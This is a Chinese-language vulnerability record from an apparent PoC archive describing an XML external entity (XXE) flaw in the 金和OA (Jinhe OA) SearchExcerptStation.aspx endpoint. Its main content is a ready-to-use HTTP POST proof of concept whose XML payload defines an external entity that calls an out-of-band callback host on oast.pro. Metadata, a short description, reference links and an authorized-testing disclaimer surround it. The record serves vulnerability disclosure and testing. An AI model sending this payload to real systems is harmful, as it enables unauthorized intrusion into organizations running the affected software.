---
title: 金和OA SearchExcerptStation.aspx XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 金和
product: 金和OA
published: '2025-10-31'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1984161753998692352
biupoc_url: https://poc.biu.life/ti/JhMdmPNaBON9XoUOFT4paQmp6POShfin1bemlteiXcUwe8yOJUD_3AujLPmsTBVAKD7_kJEZE-n4sFUKyFnfL4t8IR1v
references:
- https://mrxn.net/jswz/jhsoft-SearchExcerptStation-xxe-sqli.html
- https://cn-sec.com/archives/4643684.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://zhousa.com/archives/90731.html
- https://mrxn.net/page/10
---

# 金和OA SearchExcerptStation.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JhMdmPNaBON9XoUOFT4paQmp6POShfin1bemlteiXcUwe8yOJUD_3AujLPmsTBVAKD7_kJEZE-n4sFUKyFnfL4t8IR1v) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-10-31
- **PoC 状态**：Public

## 描述

金和OA SearchExcerptStation.aspx XXE漏洞

## PoC

```http
POST /c6/Jhsoft.Web.Appraise/SearchExcerptStation.aspx/ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 165
Content-Type: application/xml
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://d41hmt9lt95khm12lb2gjhhy9m4gh18e6.oast.pro/xxe_test">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-searchexcerptstation-aspx-xxe漏洞.http`](../../pocs/2025/2025_金和oa-searchexcerptstation-aspx-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1984161753998692352
- https://mrxn.net/jswz/jhsoft-SearchExcerptStation-xxe-sqli.html
- https://cn-sec.com/archives/4643684.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://zhousa.com/archives/90731.html
- https://mrxn.net/page/10
